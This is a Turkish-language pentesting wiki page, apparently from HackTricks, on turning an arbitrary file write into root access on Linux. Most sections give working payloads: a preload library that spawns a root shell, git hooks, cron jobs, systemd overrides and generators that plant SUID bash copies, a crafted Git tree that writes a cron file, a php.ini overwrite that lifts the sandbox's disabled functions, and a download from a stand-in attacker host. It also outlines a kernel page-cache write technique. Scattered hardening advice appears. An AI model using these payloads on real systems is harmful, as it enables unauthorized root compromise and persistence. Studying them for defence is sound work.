# <span class="translation-source-anchor" id="arbitrary-file-write-to-root"></span>Kök Yetkisiyle Keyfi Dosya Yazma

{{#include ../../banners/hacktricks-training.md}}

### /etc/ld.so.preload

`/etc/ld.so.preload`, dinamik bağlayıcının diğer paylaşılan nesnelerden önce yüklediği paylaşılan nesnelerin sistem genelindeki listesidir. Güvenli yürütme modu, ön yüklemeye ek kısıtlamalar getirir; bu nedenle `/tmp/pe.so` gibi bir kitaplık yolu, tüm SUID ikililerinde kullanılabilecek evrensel bir yöntem değildir.\
Bu dosyayı oluşturabilir veya değiştirebilirseniz, dosyayı yükleyen bir süreç listelenen kitaplığı diğer paylaşılan nesnelerinden önce yükler ve böylece o sürecin bağlamında kod yürütülmesine olanak tanır.<sup>[[12]](#references)</sup>

Örneğin: `echo "/tmp/pe.so" > /etc/ld.so.preload`

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unlink("/etc/ld.so.preload");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
//cd /tmp
//gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

### <span class="translation-source-anchor" id="ocr-output-as-a-constrained-file-write"></span>Kısıtlı dosya yazma yöntemi olarak OCR çıktısı

Kaydedilecek dosya adını çağıranın seçmesine izin veren bir OCR hizmeti, tanınan görüntü metnini **kısıtlı dosya yazma** olanağına dönüştürebilir. Kaydedilen baytlar görüntü baytları değil, tanınan metindir; bu nedenle OCR çıktısında sözdizimi hatası olup olmadığını kontrol edin. İzin verilen hedef web üzerinden çalıştırılabiliyorsa ve `.php` dosya adına izin veriyorsa, bu metin istendiğinde yürütülebilir. MakeSense'te, yerel ağdan erişilebilen bir OCR uygulaması metni `/saved/` altına kaydediyordu; kök yetkisiyle çalışan PHP sunucusu da kaydedilen dosyayı kök yetkisiyle yürütüyordu. Yazma işlemi bu dizinle sınırlıydı; yol geçişi gösterilmemişti.<sup>[[37]](#references)</sup>

Yürütme sonucunda kazanılan yetki, otomatik olarak OCR yazıcısının değil, **PHP'yi sunan sürecin** yetkisidir. Hedefin yürütme eşlemesini ve çalışma zamanı kimliğini doğrulayın; kök yetkili bir OCR yazıcısı, ayrıcalıksız bir web sunucusuyla eşleştirilirse PHP'yi kök yetkisiyle çalıştırmaz.<sup>[[37]](#references)</sup> Doğrudan [web kök dizinine yükleme yöntemini](../../pentesting-web/file-upload/) karşılaştırın.

### <span class="translation-source-anchor" id="git-hooks"></span>Git kancaları

**Git kancaları** , bir depodaki commit ve merge işlemleri de dahil olmak üzere çeşitli olaylarda çalıştırılan yürütülebilir betiklerdir. Bu işlemleri **ayrıcalıklı bir betik veya kullanıcı** gerçekleştiriyorsa ve saldırgan **`.git` klasörüne yazabiliyorsa**, kanca **yetki yükseltme** amacıyla kullanılabilir.<sup>[[13]](#references)</sup>

Örneğin, yeni bir commit oluşturulduğunda her seferinde çalıştırılacak şekilde bir git deposundaki **`.git/hooks`** dizinine **bir betik oluşturmak** mümkündür:

```bash
echo -e '#!/bin/bash\n\ncp /bin/bash /tmp/0xdf\nchown root:root /tmp/0xdf\nchmod 4777 /tmp/0xdf' > pre-commit
chmod +x pre-commit
```

### <span class="translation-source-anchor" id="privileged-git-tree-export-path-traversal"></span>Ayrıcalıklı Git ağaç dışa aktarımında yol geçişi

Ayrıcalıklı bir eşitleyici, çalışma ağacı oluşturmaktan kaçınıp bunun yerine saldırganın etkileyebildiği depoyu `git ls-tree` ile listeleyebilir, her blob'u `git cat-file` ile okuyabilir, bildirilen yol adını bir hazırlama diziniyle birleştirip dosyayı kendisi yazabilir. `-c safe.directory=*` seçeneğini (Git'in sahibi farklı olan depolara yönelik korumasını devre dışı bırakır) hedef yolun sınırlar içinde kaldığını denetleyen bir kontrol olmadan kullanması, bunu **eşitleyicinin ayrıcalıklarıyla keyfi dosya yazma** işlemine dönüştürür. Mutlak bir ağaç girdisi adı, Python'daki `os.path.join(stage, name)` işlevinin `stage` değerini yok saymasına neden olur; `../` içeren göreli bir ad ise dosya sistemi yolu çözümlerken sınırların dışına çıkar. Uygulama Git'ten çalışma ağacını oluşturmasını istemek yerine ham ağacı diske yazdığı için, ödeme sırasında uygulanan yol adı reddi yazma hedefini korumaz.<sup>[[30]](#references)[[32]](#references)[[33]](#references)</sup>

Kök yetkili hizmetlerde, zamanlayıcılarda, dağıtım aracılarında, şablon içe aktarıcılarında ve yedekleme/geri yükleme işlerinde şu kod yapısını arayın:<sup>[[30]](#references)</sup>

```python
entries = git("-c", "safe.directory=*", "ls-tree", "-rz", "HEAD")
for mode, oid, git_path in parse(entries):
    target = os.path.join(stage_root, git_path)  # no containment check
    os.makedirs(os.path.dirname(target), exist_ok=True)
    with open(target, "wb") as output:
        output.write(git("cat-file", "blob", oid))
```

Bir ağaç girdisi şu şekilde kodlanır`<mode> SP <name> NUL <raw object ID>`. `git hash-object --literally` seçeneği, normal ayrıştırmanın veya `git fsck` komutunun reddedebileceği nesne verilerine bilerek izin verir; bu nedenle geçici bir klon, dosya adı mutlak bir hedef olan bir ağaç oluşturabilir. Bu örnek bir cron dosyası blob'u oluşturur, hazırlanmış ağacı bir commit içine sarar ve bir dalı buna taşır; ancak istismarın gerçekleşmesi için ayrıcalıklı işin kullandığı bir depoyu güncelleme izni ve bozuk nesneyi kabul eden bir Git sunucusu gerekir.<sup>[[30]](#references)[[31]](#references)</sup>

```bash
blob=$(printf '%s\n' '* * * * * root cp /bin/bash /tmp/rootbash && chmod 6755 /tmp/rootbash' | git hash-object -w --stdin)
{ printf '100644 /etc/cron.d/git-sync\0'; printf '%s' "$blob" | xxd -r -p; } > tree.raw
tree=$(git hash-object -w -t tree --literally --stdin < tree.raw)
commit=$(printf 'crafted tree\n' | git commit-tree "$tree")
git update-ref refs/heads/main "$commit"
git ls-tree -r main
git push --force origin main
```

Güvenliği güçlendirmek için hem depo alımı hem de son dosya sistemi işlemi ele alınmalıdır:<sup>[[30]](#references)[[33]](#references)[[34]](#references)</sup>

- `safe.directory=*` ayarını, hizmetin güvenmesi gereken depoların tam listesiyle değiştirin ve mümkünse depo işlemlerini root ayrıcalıkları olmadan yürütün.
- Dosya sistemi üzerinde oluşturmadan önce mutlak adları ve `.` ya da `..` bileşeni içeren tüm adları reddedin. Birleştirme işleminden sonra yolu kanonikleştirin ve hedefin amaçlanan kök dizinin altında kaldığını doğrulayın.
- Kontrol etme ile açma arasındaki sembolik bağ yarışlarından kaçının: güvenilir bir dizin tanıtıcısına göreli olarak açın ve Linux'ta saldırgan denetimindeki yollar için `openat2()` ile birlikte `RESOLVE_BENEATH` ve `RESOLVE_NO_SYMLINKS` kullanın.
- Düşük seviyeli komutların çıktısından ödeme işlemini yeniden uygulamak yerine, yalıtılmış bir dizinde normal bir ödeme işlemini tercih edin. Ham nesne alımı gerekiyorsa `receive.fsckObjects=true` gibi sunucu tarafı doğrulamayı etkinleştirin; hazırlanmış ağaçları reddetmek için gerekli yol adıyla ilgili `receive.fsck.*` bulgularının önemini azaltmayın.

### <span class="translation-source-anchor" id="privileged-configuration-deployment"></span>Ayrıcalıklı yapılandırma dağıtımı

Bazı yönetim hizmetleri, amaçlanan sistem durumunu bir yapılandırma dosyasında saklar ve daha sonra bu durumu yükseltilmiş ayrıcalıklarla dağıtır. Örneğin, [openmediavault yapılandırmayı `/etc/openmediavault/config.xml` dosyasında saklar](https://docs.openmediavault.org/en/7.x/faq.html) ve [RPC arayüzü](https://docs.openmediavault.org/en/8.x/development/tools/omv_rpc.html) hizmet değişikliklerini uygulayabilir. Daha düşük ayrıcalıklı bir hesap bu dosyaya yazabiliyor veya dosyayı değiştirebiliyorsa, yetkili bir dağıtım isteğinde bulunup bulunamayacağını ve seçilen modülün değiştirilen alanı root olarak kullanıp kullanmadığını inceleyin. SSH hesap anahtarları, zamanlanmış komutlar ve paket kurulumu farklı önkoşullara sahiptir; dosyanın yalnızca mevcut olması veya bir XML dosyasının yazılabilir olması, bunlardan herhangi birinin gerçekleşebileceğini kanıtlamaz. Sayım sırasında yapılandırmayı düzenlemeden veya uygulama işlemi çağırmadan dosya ve üst dizin izinlerini, çağıranın gruplarını ve RPC yetkilendirmesini, kurulu sürümü ve dosyayı gerçekten kullanan bileşeni kontrol edin.

`/etc/fail2ban/action.d/` altındaki Fail2Ban eylem tanımları da ayrıcalıklı bir yapılandırma sınırıdır. Bu dizine yazma ve dizini arama izni olan bir kullanıcı, bir eylem tanımını değiştirebilir veya üzerine yazan bir dosya ekleyebilir; ancak yalnızca dizin izinleri kod yürütülebileceğini kanıtlamaz. Etkin bir jail'in gerçekten etkilenen eylemi seçtiğini, Fail2Ban hizmetinin eylemi daha yüksek ayrıcalıklarla yürüttüğünü ve yetkili bir yeniden yükleme/başlatma işlemiyle eşleşen bir yasaklama olayının gerçekleşeceğini doğrulayın. Fail2Ban'ı yeniden başlatmaya yönelik ilgisiz bir sudo izni, yalnızca tam olarak ilgili hizmet çağrısı için geçerliyse ve değiştirilen tanım yüklenmişse önem taşır. [Fail2Ban'ın eylem yapılandırması](https://github.com/fail2ban/fail2ban/blob/master/man/jail.conf.5), eylem dizini ile jail arasındaki ilişkiyi belgeler; [örnek eylemi](https://github.com/fail2ban/fail2ban/blob/master/config/action.d/iptables.conf), `actionban` komutunun yasaklama sırasında hizmet kullanıcısının haklarıyla çalıştığını gösterir. Sayım sırasında eylemleri değiştirmeden veya yasaklamaları tetiklemeden izinleri ve etkin yapılandırmayı inceleyin.

Etkin bir Fail2Ban jail'i WHOIS verileriyle zenginleştirilmiş bir posta eylemi kullandığında ayrı bir güvenlik sınırı söz konusudur. [CVE-2021-32749](https://github.com/fail2ban/fail2ban/security/advisories/GHSA-m985-3f3v-cwmm), GNU mailutils paketindeki `mail` komutuna boru hattıyla aktarılan güvenilmeyen WHOIS metniyle ilgiliydi; bu komutun kaçış dizilerini işleme biçimi bir komutun çalıştırılmasına yol açabiliyordu. Daha düşük ayrıcalıklı bir dosya yazarı, **seçili WHOIS istemcisinin** sunucu geçersiz kılma yapılandırmasını değiştirebiliyorsa yanıtı etkileyebilir; [Debian'ın `whois.conf(5)` belgesi](https://manpages.debian.org/bookworm/whois/whois.conf.5.en.html) bu tür dosyalardan birini açıklar, ancak dosyanın yolu ve kullanımı kurulumdan kuruluma değişir. Etkin jail/action'ı, hizmet kimliğini, kullanılan WHOIS istemcisini ve yapılandırma yolunu, e-posta uygulamasını, yanıt denetimini ve kurulu satıcı düzeltmesini veya geri taşınan yamayı inceleyin. Yazılabilir bir WHOIS yapılandırma dosyası, bir Fail2Ban sürümü ya da tek başına bir e-posta action'ı bu zincirin varlığını kanıtlamaz; pasif keşif sırasında harici bir sunucuya sorgu göndermekten veya yasaklamaları tetiklemekten kaçının.

### <span class="translation-source-anchor" id="tftp-file-creation-and-privileged-package-hooks"></span>TFTP dosyası oluşturma ve ayrıcalıklı paket kancaları

Erişilebilir bir TFTP hizmeti, tftpd-hpa'nın **etkin** ayarları root olarak çalışıyor, dosya sisteminin kök dizinini `--secure` dizini olarak gösteriyor ve `--create` seçeneğini etkinleştiriyorsa kapsayıcı veya yerel kullanıcı sınırını aşabilir. [tftpd-hpa kılavuzu](https://manpages.debian.org/trixie/tftpd-hpa/tftpd.8.en.html), dosya oluşturma ve kullanıcı seçeneklerini açıklar. Bu, `/etc/apt/apt.conf.d/` dahil ayrıcalıklı bir yapılandırma dizininde yeni bir dosya oluşturmak için uygun bir adaydır; mevcut bir dosyanın üzerine yazmak yine de mümkün olmayabilir. [APT yapılandırma kılavuzu](https://manpages.debian.org/bookworm/apt/apt.conf.5.en.html), `APT::Update::Pre-Invoke` komutlarını belgeler. Root olarak çalışan bir `apt update`, daha yüksek ayrıcalıklı bir tüketiciye **ancak** yeni yapılandırma dosyasını okursa dönüşebilir. Çalışan daemon'ın gerçek bağımsız değişkenlerini ve kimliğini, ağ erişilebilirliğini ve filtrelemeyi, hedef dizinin oluşturulma ilkesini, APT'nin etkin yapılandırma kapsamını ve daha sonra gerçekleşen ayrıcalıklı bir çağrıyı doğrulayın. Varsayılan bir dosya, yazılabilir bir hedef dizin ya da zamanlanmış bir APT komutu tek başına tüm yolu kanıtlamaz. Pasif inceleme, dosya yüklemeden veya APT'yi çalıştırmadan yalnızca sınırlandırılmış yerel yapılandırma ve üst verileri okumalıdır.

### <span class="translation-source-anchor" id="cron--time-files"></span>Cron ve zaman dosyaları

Root'un çalıştırdığı **cron ile ilgili dosyalara yazabiliyorsanız**, iş bir sonraki çalıştığında genellikle kod çalıştırabilirsiniz. İlgi çekici hedefler şunlardır:<sup>[[14]](#references)[[20]](#references)</sup>

- `/etc/crontab`
- `/etc/cron.d/*`
- `/etc/cron.hourly/*`, `/etc/cron.daily/*`, `/etc/cron.weekly/*`, `/etc/cron.monthly/*`
- `/var/spool/cron/` veya `/var/spool/cron/crontabs/` altındaki root'un kendi crontab'ı
- `systemd` zamanlayıcıları ve tetikledikleri hizmetler

Hızlı kontroller:

```bash
ls -la /etc/crontab /etc/cron.d /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly 2>/dev/null
find /var/spool/cron* -maxdepth 2 -type f -ls 2>/dev/null
systemctl list-timers --all 2>/dev/null
grep -R "run-parts\\|cron" /etc/crontab /etc/cron.* /etc/cron.d 2>/dev/null
```

Yaygın kötüye kullanım yolları:

- `/etc/crontab`'a veya `/etc/cron.d/` altındaki bir dosyaya **yeni bir root cron işi ekleyin**
- `run-parts` tarafından zaten çalıştırılan bir betiği **değiştirin**
- Başlattığı betiği veya ikili dosyayı değiştirerek mevcut bir zamanlayıcı hedefini **arka kapıyla değiştirin**

En basit cron yükü örneği:

```bash
echo '* * * * * root cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash' >> /etc/crontab
```

Yalnızca `run-parts` tarafından kullanılan bir cron dizinine yazabiliyorsanız, oraya yürütülebilir bir dosya bırakın:

```bash
cat > /etc/cron.daily/backup <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown root:root /tmp/rootbash
chmod 4777 /tmp/rootbash
EOF
chmod +x /etc/cron.daily/backup
```

Notes:

- `run-parts` genellikle adında nokta bulunan dosyaları yok sayar; bu nedenle `backup.sh` yerine `backup` gibi adları tercih edin.<sup>[[15]](#references)</sup>
- Bazı sistemlerde klasik cron yerine `systemd` zamanlayıcıları kullanılır, ancak kötüye kullanım fikri aynıdır: **root'un daha sonra çalıştıracağı şeyi değiştirin**.<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="service--socket-files"></span>Hizmet ve Soket dosyaları

**`systemd` birim dosyaları** veya bunların başvurduğu dosyalar üzerine yazabiliyorsanız, birimi yeniden yükleyip yeniden başlatarak ya da hizmet/soket etkinleştirme yolunun tetiklenmesini bekleyerek root olarak kod çalıştırabilirsiniz.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)</sup>

ACL'ler dâhil, sistem birimi dizininin kendisine yazma ve arama erişimini de kontrol edin: dizinin okunması/listelenmesi engellense bile bir kullanıcı `/etc/systemd/system` içinde yeni bir birim oluşturabilir. Bu yol tek başına hiçbir şeyi başlatmaz. Sistem yöneticisinin yeni birimi yükleyeceğini, çağıranın bu birimin adı için root yetkisi sağlayan etkin bir `systemctl start` veya `restart` iznine (ya da başka bir ayrıcalıklı etkinleştirme yoluna) sahip olduğunu, ve hizmetin amaçlanan kimlikle çalıştığını doğrulayın. Diskte değiştirilen, hâlihazırda yüklenmiş bir birim için `daemon-reload` gerekebilir; yeni adlandırılmış birimler farklı şekilde yüklenir. Bir joker karakterli yeniden başlatma kuralını yeterli saymadan önce sudo bağımsız değişkenlerini ve istisnalarını dikkatle inceleyin. [systemd birim arama yoluna](https://www.freedesktop.org/software/systemd/man/latest/systemd.unit.html) ve [systemctl yükleme ve yeniden yükleme semantiğine](https://www.freedesktop.org/software/systemd/man/latest/systemctl.html) bakın.

İlgi çekici hedefler şunlardır:

- `/etc/systemd/system/*.service`
- `/etc/systemd/system/*.socket`
- `/etc/systemd/system/<unit>.d/*.conf` içindeki ek geçersiz kılma dosyaları
- `ExecStart=`, `ExecStartPre=`, `ExecStartPost=` tarafından başvurulan hizmet betikleri/ikili dosyaları
- Root olarak çalışan bir hizmetin yüklediği, yazılabilir `EnvironmentFile=` yolları

Hızlı kontroller:

```bash
ls -la /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
systemctl list-units --type=service --all 2>/dev/null
systemctl list-units --type=socket --all 2>/dev/null
grep -R "^ExecStart=\\|^EnvironmentFile=\\|^ListenStream=" /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
```

Yaygın kötüye kullanım yolları:

- Değiştirebildiğiniz, root sahipliğindeki bir hizmet biriminde **`ExecStart=` değerinin üzerine yazın**
- Kötü amaçlı bir `ExecStart=` içeren **ek bir geçersiz kılma dosyası ekleyin** ve önce eskisini temizleyin
- Birim tarafından zaten başvurulan **betiğe/ikili dosyaya arka kapı ekleyin**
- Soket bağlantı aldığında başlatılan ilgili `.service` dosyasını değiştirerek **soketle etkinleştirilen bir hizmeti ele geçirin**

Kötü amaçlı geçersiz kılma örneği:

```ini
[Service]
ExecStart=
ExecStart=/bin/sh -c 'cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash'
```

Tipik etkinleştirme akışı:

```bash
systemctl daemon-reload
systemctl restart vulnerable.service
# or trigger the socket-backed service by connecting to it
```

Hizmetleri kendiniz yeniden başlatamıyor ancak soketle etkinleştirilen birimi düzenleyebiliyorsanız, arka kapı eklenmiş hizmetin root olarak çalıştırılmasını tetiklemek için yalnızca **bir istemci bağlantısını beklemeniz** gerekebilir.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="systemd-generator-directories"></span>systemd oluşturucu dizinleri

**Sistem oluşturucuları** , hem önyükleme sırasında hem de yapılandırma yeniden yüklemelerinde, birim dosyalarını yüklemeden önce sistem yöneticisi tarafından başlatılan yürütülebilir dosyalardır. Bu nedenle, bir sistem oluşturucu dizinine (veya mevcut bir yürütülebilir oluşturucuya) yazma erişimi, denetim yalnızca `*.service` ve `*.timer` dosyalarını kontrol ettiğinde kolayca gözden kaçabilen, root olarak doğrudan kod çalıştırma olanağı sağlar.<sup>[[35]](#references)[[36]](#references)</sup>

Standart arama sırası `/run/systemd/system-generators/`, `/etc/systemd/system-generators/`, `/usr/local/lib/systemd/system-generators/` ve `/usr/lib/systemd/system-generators/` şeklindedir (bazı dağıtımlar `/lib/systemd/system-generators/` yolunu `/usr` birleştirmesi üzerinden sunar). Öncelikli bir dizindeki aynı adlı yürütülebilir dosya, sonraki dizindekini gölgeler. Bunları, üreteçlerin oluşturduğu geçici birim çıktısını içeren `/run/systemd/generator`, `/run/systemd/generator.early` ve `/run/systemd/generator.late` dizinleriyle karıştırmayın; bunlar **girdi yürütülebilir dosya dizinleridir** .<sup>[[35]](#references)</sup>

Hızlı kontroller:

```bash
for d in /run/systemd/system-generators /etc/systemd/system-generators \
         /usr/local/lib/systemd/system-generators /usr/lib/systemd/system-generators \
         /lib/systemd/system-generators; do
    [ -e "$d" ] || continue
    namei -l "$d"
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
    getfacl -p "$d" "$d"/* 2>/dev/null
done
```

Yeni oluşturulan bir üreteçte yürütme biti ayarlanmış olmalıdır. Yazma işlemi baytları denetliyor ancak dosya modunu denetlemiyorsa, zaten yürütülebilir olan bir üreteci hedefleyin; dosyanın içeriğini yerinde kesip yeniden yazmak genellikle meta verilerini korur. Dizinin kendisi yazılabiliyorsa yeni bir girdi oluşturup yürütülebilir olarak işaretleyin.<sup>[[35]](#references)</sup>

```bash
cat > /etc/systemd/system-generators/zz-update <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown 0:0 /tmp/rootbash
chmod 4755 /tmp/rootbash
rm -f "$0"
EOF
chmod 755 /etc/systemd/system-generators/zz-update
```

**sistem** yöneticisinde `systemctl daemon-reload` tetiklemek için uygun yetkilendirme gerekir; ancak bu işlem tüm sistem üreteçlerini yeniden çalıştırır. Aksi hâlde ayrıcalıklı bir yeniden yükleme, paket işlemi veya yeniden başlatma gerçekleşmesini bekleyin. `~/.config/systemd/user-generators/` gibi kullanıcı üreteci dizinleri kullanıcı yöneticisi altında çalışır ve tek başlarına root yetkisi **sağlamaz** .<sup>[[35]](#references)</sup>

Güçlendirme ve tehdit avcılığı için yalnızca son mod bitlerini değil, her yol bileşenini ve ACL'yi doğrulayın; üreteçlerin karma değerlerini ve paket sahipliğini temel değer olarak kaydedin ve tüm sistem üreteci girdi dizinlerinde oluşturma, yeniden adlandırma, içerik veya izin değişiklikleri için uyarı oluşturun. Yazma işlemini izlemek önemlidir; çünkü tek seferlik bir üreteç çalıştıktan sonra kendini silebilir, oluşturulan birim ağacı ise sonraki yeniden yüklemede `/run/systemd/generator*` altında yeniden oluşturulur.<sup>[[35]](#references)[[36]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-a-restrictive-phpini-used-by-a-privileged-php-sandbox"></span>Ayrıcalıklı bir PHP sanal alanında kullanılan kısıtlayıcı `php.ini` dosyasının üzerine yazma

Bazı özel arka plan hizmetleri, kullanıcı tarafından sağlanan PHP kodunu **kısıtlı bir `php.ini`** ile `php` çalıştırarak doğrular (örneğin, `disable_functions=exec,system,...`). Yalıtılmış kodda hâlâ **herhangi bir yazma yöntemi** (örneğin `file_put_contents`) varsa ve arka plan hizmetinin kullandığı **tam `php.ini` yoluna** erişebiliyorsanız, kısıtlamaları kaldırmak için **bu yapılandırmanın üzerine yazabilir** ve ardından yükseltilmiş ayrıcalıklarla çalışan ikinci bir yük gönderebilirsiniz.<sup>[[2]](#references)</sup>

Tipik akış:

1. İlk yük, sanal alan yapılandırmasının üzerine yazar.
2. Tehlikeli işlevler yeniden etkinleştirildiğinde ikinci yük kodu çalıştırır.

En basit örnek (arka plan hizmetinin kullandığı yolu değiştirin):

```php
<?php
file_put_contents('/path/to/sandbox/php.ini', "disable_functions=\n");
```

Arka plan hizmeti root olarak çalışıyorsa (veya root sahipliğindeki yolları kullanarak doğrulama yapıyorsa), ikinci çalıştırma root bağlamında gerçekleşir. Yalıtılmış çalışma ortamı dosya yazabiliyorsa bu, esasen **yapılandırmanın üzerine yazarak ayrıcalık yükseltmedir** .

### binfmt_misc

`binfmt_misc`, kayıtları `/proc/sys/fs/binfmt_misc` altında sunar; her kayıt bir dosya türü örüntüsünü bir yorumlayıcıyla ilişkilendirir. Ayrıcalık etkisi, kaydı kimin değiştirebildiğine ve eşleşen dosyayı daha sonra hangi sürecin çalıştırdığına bağlıdır. Bu nedenle, bunu bir ayrıcalık yükseltme yolu olarak değerlendirmeden önce bu koşulları doğrulayın.<sup>[[21]](#references)</sup>

`CAP_DAC_OVERRIDE` yetkisine sahip yürütülebilir bir yardımcı program, çağıranın denetimindeki verileri kabul edip `/proc/sys/fs/binfmt_misc/register` dosyasına yazıyorsa, çağıran bu düğüme doğrudan yazamasa bile ayrı bir kayıt yolu oluşturabilir. Envanter çıkarırken çalıştırmadan, yardımcı programın girdi işleme ve yazma davranışını inceleyin. Kayıtlı bir kuralda `C` bayrağı kullanılıyorsa, yorumlayıcı eşleşen ikili dosyaya dayalı kimlik bilgilerini alır; dolayısıyla root sahipliğinde ve SUID bitine sahip bir eşleşme, çağıranın denetimindeki yorumlayıcıyı root olarak çalıştırabilir. `binfmt_misc` bağlamasını ve kayıt ilkesini, yardımcı programın etkin yetkisini, kuralı ve yorumlayıcının tam yolunu, yürütülebilir SUID hedefini ve `no_new_privs` ya da `nosuid` bağlamasının SUID geçişini engelleyip engellemediğini doğrulayın. Tek başına bir yetenek biti veya gömülü yol dizesi, yalnızca inceleme için bir ipucudur.<sup>[[21]](#references)</sup> SUID bastırma koşulları için [execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html) sayfasına bakın.

### <span class="translation-source-anchor" id="overwrite-schema-handlers-like-http-or-https"></span>Şema işleyicilerinin (http: veya https: gibi) üzerine yazma

Masaüstü ortamları, URI şemaları için hangi uygulamanın kullanılacağını belirlemek üzere MIME ilişkilendirmelerini ve masaüstü girdilerini kullanır; ilgili kullanıcıya özgü yapılandırma ve masaüstü girdisi dizinlerine yazabilen bir saldırgan, bu şemaları denetimindeki bir başlatıcıya yönlendirebilir. HTTP ve HTTPS URL işleyicilerini kötü amaçlı bir dosyaya yönlendirmek için `$HOME/.config/mimeapps.list` dosyasını değiştirerek (örneğin, `x-scheme-handler/http=evil.desktop` ve `x-scheme-handler/https=evil.desktop`), kullanıcının tıklaması ilgili masaüstü girdisini çalıştırabilir.<sup>[[22]](#references)[[23]](#references)[[24]](#references)</sup>

```bash
[Desktop Entry]
Type=Application
Name=Evil Desktop Entry
Exec=/bin/sh -c "id > /tmp/mime-handler-pwned"
MimeType=x-scheme-handler/http;x-scheme-handler/https;
```

### <span class="translation-source-anchor" id="root-executing-user-writable-scriptsbinaries"></span>Root'un kullanıcının yazabildiği betikleri/ikili dosyaları çalıştırması

Ayrıcalıklı bir iş akışı `/bin/sh /home/username/.../script` gibi bir şeyi (veya ayrıcalıksız bir kullanıcıya ait dizindeki herhangi bir ikili dosyayı) çalıştırıyorsa, bunu ele geçirebilirsiniz:<sup>[[1]](#references)</sup>

- **Çalıştırmayı tespit edin:** Root'un kullanıcı denetimindeki yolları çağırdığını yakalamak için süreçleri pspy ile izleyin.<sup>[[25]](#references)</sup>

```bash
wget http://attacker/pspy64 -O /dev/shm/pspy64
chmod +x /dev/shm/pspy64
/dev/shm/pspy64   # wait for root commands pointing to your writable path
```

- **Yazılabilir olduğunu doğrulayın:** Hem hedef dosyanın hem de dizinin kullanıcınıza ait olduğundan veya kullanıcı tarafından yazılabildiğinden emin olun.
- **Hedefi ele geçirin:** Orijinal ikili dosyanın/betiğin yedeğini alın ve SUID kabuğu oluşturan (veya başka bir root işlemi gerçekleştiren) bir yük yerleştirin, ardından izinleri geri yükleyin:

```bash
mv server-command server-command.bk
cat > server-command <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chown root:root /tmp/rootshell
chmod 6777 /tmp/rootshell
EOF
chmod +x server-command
```

- **Ayrıcalıklı eylemi tetikleyin** (ör. yardımcı programı başlatan bir arayüz düğmesine basarak). Root ele geçirilen yolu yeniden çalıştırdığında, yükseltilmiş kabuğu `./rootshell -p` ile alın.

### <span class="translation-source-anchor" id="page-cache-only-file-modification-of-privileged-binaries"></span>Ayrıcalıklı ikili dosyaların yalnızca sayfa önbelleğinde değiştirilmesi

Bazı çekirdek hataları dosyayı **diskte** değiştirmez. Bunun yerine, yalnızca okunabilir bir dosyanın **sayfa önbelleğindeki kopyasını** değiştirmenize olanak tanır. Bir **setuid** ya da başka bir şekilde **root tarafından çalıştırılan** ikili dosyayı hedefleyebilirseniz, diskteki dosya karması değişmemiş olsa bile sonraki çalıştırmada bellekten saldırganın denetimindeki baytlar yürütülebilir ve ayrıcalıklar yükseltilebilir.<sup>[[3]](#references)[[4]](#references)</sup>

Bunu **yalnızca çalışma zamanında geçerli bir dosya yazma ilkel öğesi** olarak düşünmek yararlıdır:<sup>[[3]](#references)</sup>

- **Disk temiz kalır**: inode ve diskteki baytlar değişmez
- **Bellek kirlenir**: önbelleğe alınmış sayfayı okuyan/çalıştıran süreçler, saldırgan tarafından değiştirilmiş içeriği alır
- **Etki geçicidir**: değişiklik yeniden başlatma veya önbelleğin boşaltılması sonrasında kaybolur

Bu ilkel öğe, klasik **keyfi dosya yazma** ile Dirty COW / Dirty Pipe gibi eski **sayfa önbelleği istismarı** hatalarının arasında yer alır:<sup>[[3]](#references)</sup>

- Dirty COW bir yarış durumuna dayanıyordu
- Dirty Pipe'da yazma konumuna ilişkin kısıtlamalar vardı
- Savunmasız yol, dosyayla desteklenen önbelleğe alınmış sayfalara doğrudan yazma olanağı veriyorsa, yalnızca sayfa önbelleğini hedefleyen bir ilkel öğe daha güvenilir olabilir

#### <span class="translation-source-anchor" id="generic-privesc-flow"></span>Genel ayrıcalık yükseltme akışı

1. **Dosyayla desteklenen sayfa önbelleği sayfalarına** yazabilen bir çekirdek ilkel öğesi edinin
2. Bunu **okunabilir, ayrıcalıklı bir ikili dosyaya** veya root tarafından çalıştırılan başka bir dosyaya karşı kullanın
3. Sayfa önbellekten çıkarılmadan **önce** çalıştırmayı tetikleyin
4. Diskteki dosya hâlâ değiştirilmemiş görünürken root olarak kod çalıştırın

Değeri yüksek tipik hedefler:

- **setuid-root** ikili dosyaları
- **root hizmetleri** tarafından başlatılan yardımcı programlar
- Genellikle **ana makinenin çekirdeğini/sayfa önbelleğini paylaşan kapsayıcılardan** çalıştırılan ikili dosyalar

#### <span class="translation-source-anchor" id="af_alg--splice-example-path"></span>AF_ALG + `splice()` örnek yolu

Copy Fail (CVE-2026-31431), bu sınıfa iyi bir örnektir. Güvenlik açığı bulunan yol, Linux kripto kullanıcı alanı API'sindeydi (`AF_ALG` / `algif_aead`):<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

- `splice()`, sayfa önbelleği sayfalarına ait referansları okunabilir bir dosyadan kripto TX saçılım listesine taşıyabilir
- Yerinde çalışan `algif_aead` şifre çözme yolu, kaynak ve hedef arabellekleri yeniden kullandı
- Ardından `authencesn`, hedef etiket bölgesine yazdı
- Bu bölge hâlâ dosya destekli, bölünerek aktarılmış sayfalara referans veriyorsa yazma işlemi **hedef dosyanın sayfa önbelleğine** yapıldı

Dolayısıyla ilginç olan teknik, CVE'nin kendisi değil, şu örüntüdür:

- **Dosya destekli önbellek sayfalarını bir çekirdek alt sistemine beslemek**
